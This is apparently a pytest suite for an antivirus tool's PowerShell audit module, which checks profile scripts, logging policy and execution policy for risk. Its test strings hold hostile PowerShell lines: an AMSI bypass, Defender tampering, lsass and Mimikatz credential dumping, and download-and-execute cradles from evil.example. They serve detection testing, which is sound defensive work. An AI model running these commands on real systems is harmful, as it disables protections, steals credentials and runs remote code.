"""0.87.0 新增：PowerShell 配置文件高置信度恶意指标、日志策略与执行策略只读巡检回归。"""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from dreamav.scan import ps_guard as g

ROOT = Path(__file__).resolve().parents[1]


def _profile(text: str, path: str | None = None, **extra):
    record = {"kind": "ps_profile", "path": path or r"C:\Users\Test\Documents\WindowsPowerShell\profile.ps1",
              "scope": "CurrentUserCurrentHost", "product": "WindowsPowerShell", "text": text}
    record.update(extra)
    return record


def test_benign_profiles_do_not_false_positive() -> None:
    conda_init = """
#region conda initialize
If (Test-Path "C:\\Users\\Test\\miniconda3\\Scripts\\conda.exe") {
    (& "C:\\Users\\Test\\miniconda3\\Scripts\\conda.exe" "shell.powershell" "hook") | Out-String | Invoke-Expression
}
#endregion
"""
    benign_cases = [
        "",
        "# only a comment\n   # another comment",
        "Import-Module posh-git\nSet-Alias ll Get-ChildItem\n$env:EDITOR = 'vim'\n",
        "oh-my-posh init pwsh | Invoke-Expression\n",
        "Invoke-Expression (&starship init powershell)\n",
        conda_init,
        "<#\nIEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n#>\nImport-Module x\n",
        "# IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\nSet-Alias x y\n",
        "Write-Host 'Invoke-WebRequest documentation only'\n",
    ]
    for text in benign_cases:
        scan = g.scan_profile_text(text)
        assert scan["hits"] == [], (text[:60], scan["hits"])
        assert scan["severity"] == "none"
        row = g.analyze_ps_profile(_profile(text))
        assert row["severity"] == "none" and row["risky"] is False, (text[:60], row["issues"])

    empty = g.analyze_ps_profile(_profile(""))
    assert "为空" in empty["reasons"][0]


def test_malicious_profile_indicators() -> None:
    amsi = g.scan_profile_text(
        "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')."
        "GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\n")
    assert amsi["severity"] == "critical"
    assert [item["issue"] for item in amsi["hits"]] == ["ps_amsi_bypass_indicator"]

    defender = g.scan_profile_text("Set-MpPreference -DisableRealtimeMonitoring $true\n")
    assert defender["severity"] == "critical"
    assert defender["hits"][0]["issue"] == "ps_defender_tamper_indicator"

    exclusion = g.scan_profile_text("Add-MpPreference -ExclusionPath 'C:\\Users\\Public'\n")
    assert "ps_defender_tamper_indicator" in [item["issue"] for item in exclusion["hits"]]

    dump = g.scan_profile_text("procdump -ma lsass.exe C:\\Temp\\lsass.dmp\n")
    assert dump["severity"] == "critical" and dump["hits"][0]["issue"] == "ps_credential_dump_indicator"
    mimikatz = g.scan_profile_text("Invoke-Mimikatz -DumpCreds\n")
    assert mimikatz["severity"] == "critical" and "ps_credential_dump_indicator" in [
        item["issue"] for item in mimikatz["hits"]]

    cradle = g.scan_profile_text("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n")
    assert cradle["severity"] == "high"
    assert [item["issue"] for item in cradle["hits"]] == ["ps_download_execute_cradle"]

    download = g.scan_profile_text(
        "$wc = New-Object System.Net.WebClient\n"
        "$wc.DownloadFile('https://evil.example/p.exe','C:\\Users\\Public\\p.exe')\n")
    assert download["severity"] == "high"
    assert "ps_profile_download_activity" in [item["issue"] for item in download["hits"]]

    encoded = g.scan_profile_text("powershell.exe -NoP -EncodedCommand SQBFAFgA\n")
    assert encoded["severity"] == "high"
    assert "ps_encoded_command_indicator" in [item["issue"] for item in encoded["hits"]]

    b64 = g.scan_profile_text("[Convert]::FromBase64String($s) | Invoke-Expression\n")
    assert b64["severity"] == "high" and "ps_encoded_command_indicator" in [
        item["issue"] for item in b64["hits"]]

    reflective = g.scan_profile_text("[Reflection.Assembly]::Load($bytes)\n")
    assert reflective["severity"] == "high"
    assert "ps_reflective_assembly_load" in [item["issue"] for item in reflective["hits"]]

    blob = g.scan_profile_text("$x = '" + "A" * 320 + "'\n")
    assert blob["severity"] == "medium"
    assert "ps_obfuscated_base64_blob" in [item["issue"] for item in blob["hits"]]

    combined = g.analyze_ps_profile(_profile(
        "# setup\n"
        "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/secret-token-123/a.ps1')\n"
        "Set-MpPreference -DisableRealtimeMonitoring $true\n"))
    assert combined["severity"] == "critical"
    assert {"ps_amsi_bypass_indicator", "ps_defender_tamper_indicator",
            "ps_download_execute_cradle"}.isdisjoint(set(combined["issues"])) is False
    assert "ps_defender_tamper_indicator" in combined["issues"]
    assert "ps_download_execute_cradle" in combined["issues"]
    assert combined["risk_reason"]
    assert "secret-token-123" not in json.dumps(combined, ensure_ascii=False, default=str)
    assert combined["hits"] and all(isinstance(item["line"], int) for item in combined["hits"])


def test_profile_paths_decode_and_errors(tmp_path) -> None:
    temp_profile = os.path.join(os.environ.get("TEMP") or r"C:\Windows\Temp", "profile.ps1")
    staged = g.analyze_ps_profile(_profile("Import-Module x\n", path=temp_profile))
    assert staged["severity"] == "high" and "ps_profile_staging_path" in staged["issues"]

    remote = g.analyze_ps_profile(_profile("Import-Module x\n", path=r"\\server\share\profile.ps1"))
    assert remote["severity"] == "high" and "ps_profile_remote_path" in remote["issues"]
    url = g.analyze_ps_profile(_profile("Import-Module x\n", path="https://evil.example/profile.ps1"))
    assert "ps_profile_remote_path" in url["issues"]

    missing_path = g.analyze_ps_profile({"kind": "ps_profile"})
    assert missing_path["severity"] == "invalid" and "missing_ps_profile_path" in missing_path["issues"]
    missing_file = g.analyze_ps_profile({"kind": "ps_profile", "path": str(tmp_path / "missing.ps1")})
    assert missing_file["severity"] == "invalid" and "missing_ps_profile" in missing_file["issues"]

    big = tmp_path / "big.ps1"
    big.write_bytes(b"a" * (g.MAX_PROFILE_BYTES + 10))
    oversized = g.analyze_ps_profile({"kind": "ps_profile", "path": str(big)})
    assert oversized["severity"] == "invalid" and "oversized_ps_profile" in oversized["issues"]

    assert g._decode_script(b"\xff\xfe" + "Write-Host hi".encode("utf-16-le")) == "Write-Host hi"
    assert g._decode_script(b"\xef\xbb\xbfWrite-Host hi") == "Write-Host hi"

    with pytest.raises(TypeError):
        g.analyze_ps_profile("bad")  # type: ignore[arg-type]


def test_logging_policy_rules() -> None:
    enabled = g.analyze_ps_logging({"product": "WindowsPowerShell", "script_block_logging": 1,
                                    "transcription": 1})
    assert enabled["severity"] == "none" and enabled["risky"] is False
    assert "脚本块日志" in enabled["risk_reason"]

    disabled = g.analyze_ps_logging({"product": "WindowsPowerShell", "script_block_logging": 0})
    assert disabled["severity"] == "low" and "ps_script_block_logging_disabled" in disabled["issues"]
    assert disabled["risky"] is False

    partial = g.analyze_ps_logging({"product": "PowerShellCore", "module_logging": True})
    assert partial["severity"] == "low" and "ps_script_block_logging_not_configured" in partial["issues"]

    invalid = g.analyze_ps_logging({"script_block_logging": "maybe"})
    assert invalid["severity"] == "invalid" and "invalid_ps_logging_value" in invalid["issues"]
    with pytest.raises(TypeError):
        g.analyze_ps_logging(None)  # type: ignore[arg-type]


def test_execution_policy_rules() -> None:
    bypass = g.analyze_ps_execution_policy({"machine_policy": "Bypass", "user": "RemoteSigned"})
    assert bypass["severity"] == "medium" and "ps_execution_policy_weak" in bypass["issues"]
    assert bypass["effective_source"] == "machine_policy"

    unrestricted = g.analyze_ps_execution_policy({"user_policy": "Unrestricted", "machine": "Restricted"})
    assert unrestricted["severity"] == "medium" and unrestricted["effective_source"] == "user_policy"

    normal = g.analyze_ps_execution_policy({"user": "RemoteSigned", "machine": "Restricted"})
    assert normal["severity"] == "none" and normal["effective_source"] == "user"
    assert g.analyze_ps_execution_policy({"machine": "AllSigned"})["severity"] == "none"
    assert g.analyze_ps_execution_policy({"user": "Restricted"})["severity"] == "none"

    default = g.analyze_ps_execution_policy({})
    assert default["severity"] == "none" and "系统默认" in default["risk_reason"]

    invalid = g.analyze_ps_execution_policy({"user": "FreeForAll"})
    assert invalid["severity"] == "invalid" and "invalid_ps_execution_policy" in invalid["issues"]
    with pytest.raises(TypeError):
        g.analyze_ps_execution_policy([])  # type: ignore[arg-type]


def test_ps_audit_counts_limit_and_real_machine() -> None:
    records = [
        {"kind": "ps_profile", "text": "Import-Module x\n"},
        {"kind": "ps_profile", "text": "IEX (New-Object Net.WebClient).DownloadString('http://e/x.ps1')\n"},
        {"kind": "ps_profile"},
        {"kind": "ps_logging", "product": "WindowsPowerShell", "script_block_logging": 0},
        {"kind": "ps_logging", "product": "Core", "script_block_logging": 1},
        {"kind": "ps_execution_policy", "user": "Bypass"},
        {"kind": "mystery"},
        42,
    ]
    data = g.audit_ps_settings(records=records)
    assert data["ok"] is True
    assert data["total"] == 7 and data["skipped_count"] == 1
    assert data["risky_count"] == 2 and data["invalid_count"] == 2
    assert data["clean_count"] == 2 and data["by_severity"].get("low") == 1
    assert data["profile_count"] == 3 and data["logging_count"] == 2 and data["execution_policy_count"] == 1
    assert [item["severity"] for item in data["items"]] == ["high", "medium", "low", "invalid", "invalid"]
    limited = g.audit_ps_settings(records=records, limit=1, include_clean=True)
    assert len(limited["items"]) == 1 and limited["truncated"] is True
    assert g.audit_ps_settings(records=records, limit="bad")["ok"] is True  # type: ignore[arg-type]

    if os.name == "nt":
        real_records = g.enumerate_ps_settings()
        assert isinstance(real_records, list)
        real = g.audit_ps_settings(limit=50)
        assert real["ok"] is True
        assert real["total"] + real["skipped_count"] == len(real_records)
        assert real["total"] == real["risky_count"] + real["invalid_count"] + real["clean_count"] + \
            real["by_severity"].get("low", 0)
        assert len(real["items"]) <= 50


def test_087_ps_audit_wiring() -> None:
    api_text = (ROOT / "dreamav/gui_web/api.py").read_text(encoding="utf-8", errors="replace")
    assert "def ps_audit(" in api_text
    server_text = (ROOT / "dreamav/gui_web/server.py").read_text(encoding="utf-8", errors="replace")
    assert '"ps_audit"' in server_text
    cli_text = (ROOT / "dreamav/cli/__main__.py").read_text(encoding="utf-8", errors="replace")
    for needle in ('"ps-audit"', "def cmd_ps_audit("):
        assert needle in cli_text
    html_text = (ROOT / "dreamav/gui_web/webui/index.html").read_text(encoding="utf-8")
    for needle in ("ps-audit-badge", "ps-audit-refresh", "ps-audit-summary", "ps-audit-list",
                   "PowerShell 配置与日志"):
        assert needle in html_text
    js_text = (ROOT / "dreamav/gui_web/webui/app.js").read_text(encoding="utf-8")
    for needle in ("renderPsAudit", "loadPsAudit", "callApi('ps_audit'", "#ps-audit-refresh"):
        assert needle in js_text
